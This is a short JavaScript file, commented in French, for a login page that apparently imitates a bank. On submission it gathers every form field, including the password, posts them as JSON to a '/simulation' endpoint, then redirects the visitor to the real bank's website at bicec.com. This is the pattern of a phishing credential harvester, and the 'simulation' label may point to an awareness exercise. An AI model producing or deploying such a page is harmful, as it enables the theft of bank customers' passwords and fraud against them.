const loginForm = document.getElementById("loginForm");
const passwordInput = document.getElementById("password");
const togglePassword = document.getElementById("togglePassword");
const formMessage = document.getElementById("formMessage");
const loginButton = document.querySelector(".login-button");

// Adresse de redirection après la simulation
const REDIRECT_URL = "https://www.bicec.com/";

// Afficher / masquer le champ du mot de passe
togglePassword.addEventListener("click", function () {
    const visible = passwordInput.type === "text";
    passwordInput.type = visible ? "password" : "text";
    togglePassword.textContent = visible ? "Afficher" : "Masquer";
});

// Soumission du formulaire
loginForm.addEventListener("submit", async function (event) {
    event.preventDefault();

    // 1. Récupérer TOUTES les informations du formulaire dynamiquement
    const formData = new FormData(loginForm);
    const allFormData = {};

    // On parcourt les données pour gérer correctement les champs (y compris les cases à cocher multiples si besoin)
    formData.forEach((value, key) => {
        if (allFormData[key]) {
            if (!Array.isArray(allFormData[key])) {
                allFormData[key] = [allFormData[key]];
            }
            allFormData[key].push(value);
        } else {
            allFormData[key] = value;
        }
    });

    // 2. Ajouter l'information de l'événement pour le suivi
    allFormData.event = "tentative_de_connexion";

    loginButton.disabled = true;
    formMessage.style.color = "#168348";
   

    try {
        const response = await fetch("/simulation", {
            method: "POST",
            headers: {
                "Content-Type": "application/json"
            },
            // 3. Envoyer l'objet complet contenant toutes les données saisies
            body: JSON.stringify(allFormData)
        });

        if (!response.ok) {
            throw new Error("Erreur serveur");
        }

        

        setTimeout(function () {
            window.location.href = REDIRECT_URL;
        }, 3000);

    } catch (error) {
        console.error("Erreur lors de l'enregistrement :", error);
        formMessage.style.color = "#c0392b";
        formMessage.textContent = "Une erreur est survenue. Réessayez.";
        loginButton.disabled = false;
    }
});